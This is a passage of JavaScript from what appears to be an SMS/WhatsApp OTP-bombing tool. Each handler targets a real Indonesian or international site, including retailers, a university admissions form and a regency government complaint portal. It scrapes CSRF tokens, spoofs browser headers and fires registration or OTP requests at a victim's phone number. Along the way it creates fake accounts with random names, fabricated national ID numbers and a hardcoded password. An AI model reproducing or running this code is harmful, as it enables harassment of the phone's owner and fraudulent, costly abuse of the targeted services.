                    const otpUrl = `https://bebeclub.co.id/membership/otp-login/?phone=${encodeURIComponent(formattedPhone)}&old_phone=${encodeURIComponent(formattedPhone)}`;

                    return fetchApi(otpUrl, {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/javascript, */*; q=0.01',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded',
                            'origin': 'https://bebeclub.co.id',
                            'referer': 'https://bebeclub.co.id/membership/api/otp',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'x-csrf-token': currentCsrf,
                            'x-newrelic-id': 'UA4HUV5TARAEUllUAQkDVFI=',
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            phone: formattedPhone,
                            old_phone: formattedPhone
                        }).toString()
                    });
                }, (data) => {
                    if (data?.statuscode === 1) return true;
                    if (data?.code === '20' || data?.code === '200') return true;
                    if (data?.status === true && data?.message && !data.message.toLowerCase().includes('tidak ditemukan')) return true;
                    return false;
                })
            },

            // EIGER
            {
                name: 'EIGER',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else if (!raw.startsWith('62')) raw = '62' + raw;

                    const formattedPhone = raw;
                    const formattedPhoneOtp = '+' + raw;

                    const randomStr = Array.from({ length: 12 }, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 36)]).join('');
                    const randomEmail = `user${randomStr}@gmail.com`;
                    const randomName = Array.from({ length: 8 }, () => 'abcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 26)]).join('');
                    const randomPassword = randomName.charAt(0).toUpperCase() + randomName.slice(1) + '123@';


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const registerResp = await fetchApi('https://careloyalty.eigerindo.co.id/api/v1/register', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'content-type': 'application/json',
                            'user-agent': profile.userAgent,
                            'origin': 'https://careloyalty.eigerindo.co.id',
                            'referer': 'https://careloyalty.eigerindo.co.id/'
                        },
                        body: JSON.stringify({
                            name: randomName,
                            email: randomEmail,
                            mobile_phone: formattedPhone,
                            password: randomPassword,
                            password_confirmation: randomPassword,
                            accept_privacy_policy: true,
                            'g-recaptcha-response': '',
                            type: 'web'
                        })
                    });
                    updateCookies(registerResp);

                    return fetchApi('https://careloyalty.eigerindo.co.id/api/v1/otp/send', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'content-type': 'application/json',
                            'user-agent': profile.userAgent,
                            'origin': 'https://careloyalty.eigerindo.co.id',
                            'referer': 'https://careloyalty.eigerindo.co.id/',
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({
                            mobile_phone: formattedPhoneOtp,
                            via: 'whatsapp'
                        })
                    });
                }, (data, response) => {
                    if ([200, 201, 204].includes(response?.status)) return true;
                    if (data?.code === 200 || data?.message === 'success') return true;
                    return false;
                })
            },

            // GARASI
            {
                name: 'GARASI',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    else if (!raw.startsWith('0')) raw = '0' + raw;
                    const formattedPhone = raw;


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const registerResp = await fetchApi('https://garasi.id/account/register', {
                        headers: {
                            'authority': 'garasi.id',
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'cache-control': 'max-age=0',
                            'referer': 'https://www.google.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'document',
                            'sec-fetch-mode': 'navigate',
                            'sec-fetch-site': 'same-origin',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(registerResp);

                    const html = await registerResp.text();

                    let csrfToken = null;

                    let tokenInput = html.match(/<input[^>]*name="_token"[^>]*value="([^"]+)"/);
                    if (tokenInput) csrfToken = tokenInput[1];
                    if (!csrfToken) {
                        const csrfMeta = html.match(/<meta[^>]*name="csrf-token"[^>]*content="([^"]+)"/);
                        if (csrfMeta) csrfToken = csrfMeta[1];
                    }
                    if (!csrfToken) {
                        const xsrfCookie = cookieJar.match(/XSRF-TOKEN=([^;]+)/);
                        if (xsrfCookie) csrfToken = xsrfCookie[1];
                    }
                    if (!csrfToken) return registerResp;

                    return fetchApi('https://garasi.id/api/users/register/whatsapp', {
                        method: 'POST',
                        headers: {
                            'authority': 'garasi.id',
                            'accept': 'application/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'frontend-mode': 'csr',
                            'frontend-version': '1819',
                            'origin': 'https://garasi.id',
                            'referer': 'https://garasi.id/account/register',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'x-xsrf-token': csrfToken,
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({
                            tnc_privacy_confirmation: true,
                            password: 'Xvision666@',
                            username: formattedPhone
                        })
                    });
                }, (data) => {
                    if (data?.error?.code === 'ERROR_OTP_REQUIRED_VERIFICATION') return true;
                    if (data?.error?.message?.toLowerCase().includes('otp')) return true;
                    if (data?.success === true) return true;
                    return false;
                })
            },

            // STIKESDHB
            {
                name: 'STIKESDHB',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    if (!raw.startsWith('0')) raw = '0' + raw;
                    const formattedPhone = raw;

                    const namaList = ['Budi', 'Siti', 'Agus', 'Dewi', 'Rudi', 'Ani', 'Joko', 'Rina', 'Andi', 'Maya', 'Haha', 'Wkwk', 'Tes', 'Coba', 'User'];
                    const randomName = `${namaList[Math.floor(Math.random() * namaList.length)]}${Math.floor(Math.random() * 999)}`;

                    const randomEmail = `user${Date.now()}${Math.floor(Math.random() * 9999)}@gmail.com`;

                    const nikRand = String(Math.floor(Math.random() * 999999999999)).padStart(12, '0').slice(0, 12);
                    const randomNik = '3516' + nikRand;


                    return fetchApi('https://pmb.stikesdhb.ac.id/wp-admin/admin-ajax.php', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://pmb.stikesdhb.ac.id',
                            'referer': 'https://pmb.stikesdhb.ac.id/formulir-pendaftaran/?tipe=mandiri',
                            'x-requested-with': 'XMLHttpRequest',
                            'user-agent': profile.userAgent
                        },
                        body: new URLSearchParams({
                            pmb_nama_lengkap: randomName,
                            pmb_nik: randomNik,
                            pmb_email: randomEmail,
                            pmb_tlp: formattedPhone,
                            pmb_pilihan1: 'S1 Ilmu Kesehatan Masyarakat RPL',
                            pmb_jalur: 'Seleksi',
                            pmb_asal: 'smk 6',
                            pmb_sumber: 'Google',
                            SumberLainnya: '',
                            pmb_alumni: 'Ya',
                            action: 'aksi_pmb'
                        }).toString()
                    });
                }, (data) => {
                    if (typeof data !== 'string') return false;
                    return data.includes('Terimakasih') || data.includes('Virtual Account');
                })
            },

            // KUAISHOU
            {
                name: 'KUAISHOU',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    if (raw.startsWith('0')) raw = raw.substring(1);
                    const formattedPhone = raw;


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const loginUrl = 'https://sso.corp.kuaishou.com/cas/login?service=https%3A%2F%2Fdocs.corp.kuaishou.com%2Faccessproxy_sso_callback%3Fredirect_url%3DLw%3D%3D';

                    const pageResp = await fetchApi(loginUrl, {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(pageResp);

                    const html = await pageResp.text();

                    let executionId = null;
                    let match = html.match(/<div\s+id="sso-passer"[^>]*execution="([^"]+)"/);
                    if (match) executionId = match[1];
                    if (!executionId) {
                        match = html.match(/name="execution"\s+value="([^"]+)"/);
                        if (match) executionId = match[1];
                    }
                    if (!executionId) {
                        match = html.match(/execution["']?\s*[=:]\s*["']([^"'\s]+)/i);
                        if (match) executionId = match[1];
                    }
                    if (!executionId) return pageResp;

                    let baseRequestId = '';
                    const ridMatch = html.match(/base-request-id="([^"]+)"/);
                    if (ridMatch) baseRequestId = ridMatch[1];

                    const timestamp = Date.now();
                    const randomNum = Math.floor(Math.random() * 999999999);
                    const requestId = baseRequestId || `${executionId.slice(0, 32)}-${timestamp}-${randomNum}`;

                    return fetchApi('https://sso.corp.kuaishou.com/cas/ks/v1/sms/send', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json; charset=UTF-8',
                            'origin': 'https://sso.corp.kuaishou.com',
                            'referer': loginUrl,
                            'sso-request-id': requestId,
                            'user-agent': profile.userAgent,
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({
                            countryCode: '+62',
                            smsPhone: formattedPhone
                        })
                    });
                }, (data) => data?.code === 200 && data?.success === true)
            },

            // ANYTIMEASTRO
            {
                name: 'ANYTIMEASTRO',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    else if (raw.startsWith('0')) raw = raw.substring(1);

                    const formattedPhone = raw;


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const pageUrl = 'https://www.anytimeastro.com/chat-with-astrologer/';

                    const initResp = await fetchApi(pageUrl, {
                        headers: {
                            'authority': 'www.anytimeastro.com',
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(initResp);

                    const html = await initResp.text();

                    let formToken = null;
                    let match = html.match(/<input[^>]*name=["']__RequestVerificationToken["'][^>]*value=["']([^"']+)["']/i);
                    if (match) formToken = match[1];
                    if (!formToken) {
                        match = html.match(/<meta[^>]*name=["']__RequestVerificationToken["'][^>]*content=["']([^"']+)["']/i);
                        if (match) formToken = match[1];
                    }
                    if (!formToken) return initResp;

                    return fetchApi('https://www.anytimeastro.com/account/registermobile/', {
                        method: 'POST',
                        headers: {
                            'authority': 'www.anytimeastro.com',
                            'accept': 'application/json, text/javascript, */*; q=0.01',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://www.anytimeastro.com',
                            'referer': pageUrl,
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            ContactMobile: formattedPhone,
                            MobCode: '+62',
                            trackingUrl: '',
                            ReferralCode: '',
                            reCaptchaResponse: '',
                            AcceptHuman: 'true',
                            CountryCode: 'id',
                            ConfirmMobile: '',
                            AcceptHumanenabled: '1',
                            captchaenabled: '0',
                            __RequestVerificationToken: formToken
                        }).toString()
                    }, 120000);
                }, (data) => {
                    if (data?.IsSignUp === true) return true;
                    if (data?.OtpRequestId) return true;
                    return false;
                })
            },

            // DOLPHIN
            {
                name: 'DOLPHIN',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    else if (raw.startsWith('0')) raw = raw.substring(1);

                    const formattedPhone = '+62' + raw;


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const initResp = await fetchApi('https://learnatdolphin.com/', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'upgrade-insecure-requests': '1',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(initResp);

                    return fetchApi('https://learnatdolphin.com/wp-json/dma/v1/auth/request', {
                        method: 'POST',
                        headers: {
                            'authority': 'learnatdolphin.com',
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://learnatdolphin.com',
                            'referer': 'https://learnatdolphin.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({ phone: formattedPhone })
                    });
                }, (data) => data?.success === true)
            },

            // KUKAR
            {
                name: 'KUKAR',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    else if (raw.startsWith('0')) raw = raw.substring(1);

                    const formattedPhone = '62' + raw;

                    const dd = Math.floor(Math.random() * 28) + 1;
                    const mm = Math.floor(Math.random() * 12) + 1;
                    const yy = Math.floor(Math.random() * 30) + 70;
                    const tanggal = `${String(dd).padStart(2, '0')}${String(mm).padStart(2, '0')}${yy}`;
                    const urutan = Array.from({length: 6}, () => '0123456789'[Math.floor(Math.random() * 10)]).join('');
                    const nik = '6402' + tanggal + urutan;


                    return fetchApi('https://api-pengaduan.kukarkab.go.id/api/auth/register', {
                        method: 'POST',
                        headers: {
                            'authority': 'api-pengaduan.kukarkab.go.id',
                            'accept': 'application/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://pengaduan.kukarkab.go.id',
                            'referer': 'https://pengaduan.kukarkab.go.id/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-site',
                            'user-agent': profile.userAgent
                        },
                        body: JSON.stringify({
                            nik: nik,
                            no_hp: formattedPhone,
                            consent: true
                        })
                    });
                }, (data) => data?.success === true)
            },

            // DROSAT
            {
                name: 'DROSAT',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    else if (raw.startsWith('0')) raw = raw.substring(1);

                    const formattedPhone = '62' + raw;


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const initResp = await fetchApi('https://drosat.com/login', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'cache-control': 'max-age=0',
                            'referer': 'https://www.google.com/',
                            'upgrade-insecure-requests': '1',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(initResp);

                    const html = await initResp.text();
                    const csrfMatch = html.match(/<meta[^>]*name="csrf-token"[^>]*content="([^"]+)"/);
                    if (!csrfMatch) return initResp;

                    return fetchApi('https://drosat.com/api/drosatAcademic/register', {
                        method: 'POST',
                        headers: {
                            'authority': 'drosat.com',
                            'accept': 'application/json',
                            'accept-language': 'ar',
                            'content-type': 'application/json',
                            'origin': 'https://drosat.com',
                            'referer': 'https://drosat.com/login',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'x-csrf-token': csrfMatch[1],
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({
                            account_type: 'parent',
                            name: 'gaahhahw',
                            phone: formattedPhone,
                            password: 'Xvision666@',
                            password_confirmation: 'Xvision666@'
                        })
                    });
                }, (data) => {
                    if (data?.success || data?.status === 'success') return true;
                    if (data?.data?.id) return true;
                    return false;
                })
            },

            // YALLA TICKET
            {
                name: 'YALLA TICKET',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    else if (raw.startsWith('0')) raw = raw.substring(1);

                    const phoneOnly = raw;
                    const dialCode = '+62';
                    const dialCountry = 'ID';


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const initResp = await fetchApi('https://yallaticket.io/customer/signup', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'cache-control': 'max-age=0',
                            'referer': 'https://www.google.com/',
                            'upgrade-insecure-requests': '1',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(initResp);

                    const html = await initResp.text();
                    let token = null;
                    const tokenMatch = html.match(/<input[^>]*name="_token"[^>]*value="([^"]+)"/);
                    if (tokenMatch) token = tokenMatch[1];
                    if (!token) {
                        const metaMatch = html.match(/<meta[^>]*name="csrf-token"[^>]*content="([^"]+)"/);
                        if (metaMatch) token = metaMatch[1];
                    }
                    if (!token) return initResp;

                    return fetchApi('https://yallaticket.io/customer/start/send', {
                        method: 'POST',
                        headers: {
                            'authority': 'yallaticket.io',
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'cache-control': 'max-age=0',
                            'content-type': 'application/x-www-form-urlencoded',
                            'origin': 'https://yallaticket.io',
                            'referer': 'https://yallaticket.io/customer/signup',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'document',
                            'sec-fetch-mode': 'navigate',
                            'sec-fetch-site': 'same-origin',
                            'sec-fetch-user': '?1',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent,
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            _token: token,
                            from: 'signup',
                            dial_code: dialCode,
                            dial_country: dialCountry,
                            phone: phoneOnly,
                            invite_code: ''
                        }).toString()
                    });
                }, (data, response) => {
                    if ([301, 302, 303, 307, 308].includes(response?.status)) return true;
                    if (response?.status === 200 && response?.url && (
                        response.url.includes('/verify') ||
                        response.url.includes('/otp') ||
                        response.url.includes('/start')
                    )) return true;
                    return false;
                })
            },

            // RIVA-APP
            {
                name: 'RIVA-APP',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    else if (raw.startsWith('0')) raw = raw.substring(1);

                    const phoneOnly = raw;
                    const countryCode = '62';


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const csrfResp = await fetchApi('https://riva-app.com/csrf-refresh', {
                        headers: {
                            'authority': 'riva-app.com',
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://riva-app.com/lumi/wheel',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(csrfResp);

                    const csrfData = await csrfResp.json();
                    const csrfToken = csrfData?.token;
                    if (!csrfToken) return csrfResp;

                    return fetchApi('https://riva-app.com/lumi/send-otp', {
                        method: 'POST',
                        headers: {
                            'authority': 'riva-app.com',
                            'accept': 'application/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://riva-app.com',
                            'referer': 'https://riva-app.com/lumi/wheel',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'x-csrf-token': csrfToken,
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({
                            first_name: 'unpa',
                            last_name: 'hsjsh',
                            phone: phoneOnly,
                            country_code: countryCode,
                            origin: 'wheel'
                        })
                    });
                }, (data) => data?.success === true)
            },

            // TIC-LY
            {
                name: 'TIC-LY',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    const formattedPhone = '+62' + raw;


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://www.tic-ly.com/sms-signup', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'upgrade-insecure-requests': '1',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    const csrfMatch = html.match(/<meta[^>]*name="csrf-token"[^>]*content="([^"]+)"/);
                    if (!csrfMatch) return getResp;

                    return fetchApi('https://www.tic-ly.com/contact/verify-phone', {
                        method: 'POST',
                        headers: {
                            'authority': 'www.tic-ly.com',
                            'accept': 'application/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://www.tic-ly.com',
                            'referer': 'https://www.tic-ly.com/sms-signup',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'x-csrf-token': csrfMatch[1],
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({ phone: formattedPhone })
                    });
                }, (data) => data?.success === true)
            },

            // SARINAH
            {
                name: 'SARINAH',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    else if (!raw.startsWith('0')) raw = '0' + raw;

                    const phoneDisplay = raw;


                    const baseHeaders = {
                        'accept': 'application/json, text/plain, */*',
                        'accept-language': getRandomAcceptLanguage(),
                        'origin': 'https://www.sarinahclub.id',
                        'referer': 'https://www.sarinahclub.id/register',
                        'sec-ch-ua': profile.secChUa,
                        'sec-ch-ua-mobile': profile.secChUaMobile,
                        'sec-ch-ua-platform': profile.secChUaPlatform,
                        'sec-fetch-dest': 'empty',
                        'sec-fetch-mode': 'cors',
                        'sec-fetch-site': 'cross-site',
                        'user-agent': profile.userAgent
                    };

                    await fetchApi(`https://api.sarinah.vernoss.io/v1/auth/register/availability/${phoneDisplay}`, {
                        method: 'POST',
                        headers: baseHeaders
                    });

                    return fetchApi('https://api.sarinah.vernoss.io/v1/auth/request_otp', {
                        method: 'POST',
                        headers: {
                            ...baseHeaders,
                            'content-type': 'application/json',
                            'Referer': `https://www.sarinahclub.id/register?phone=${phoneDisplay}&type=REGISTER`,
                            'Referrer-Policy': 'no-referrer-when-downgrade'
                        },
                        body: JSON.stringify({
                            connection: 'WHATSAPP',
                            target: phoneDisplay,
                            type: 'REGISTER'
                        })
                    });
                }, (data) => data?.status === '00')
            },

            // MOLADINGROUP
            {
                name: 'MOLADINGROUP',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    if (raw.startsWith('0')) raw = raw.substring(1);


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const pageUrl = 'https://moladingroup.com/pembiayaan-dealer/form-pendaftaran/';

                    const getResp = await fetchApi(pageUrl, {
                        headers: {
                            'authority': 'moladingroup.com',
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'document',
                            'sec-fetch-mode': 'navigate',
                            'sec-fetch-site': 'cross-site',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    return fetchApi('https://moladingroup.com/wp-admin/admin-ajax.php', {
                        method: 'POST',
                        headers: {
                            'authority': 'moladingroup.com',
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://moladingroup.com',
                            'referer': pageUrl,
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
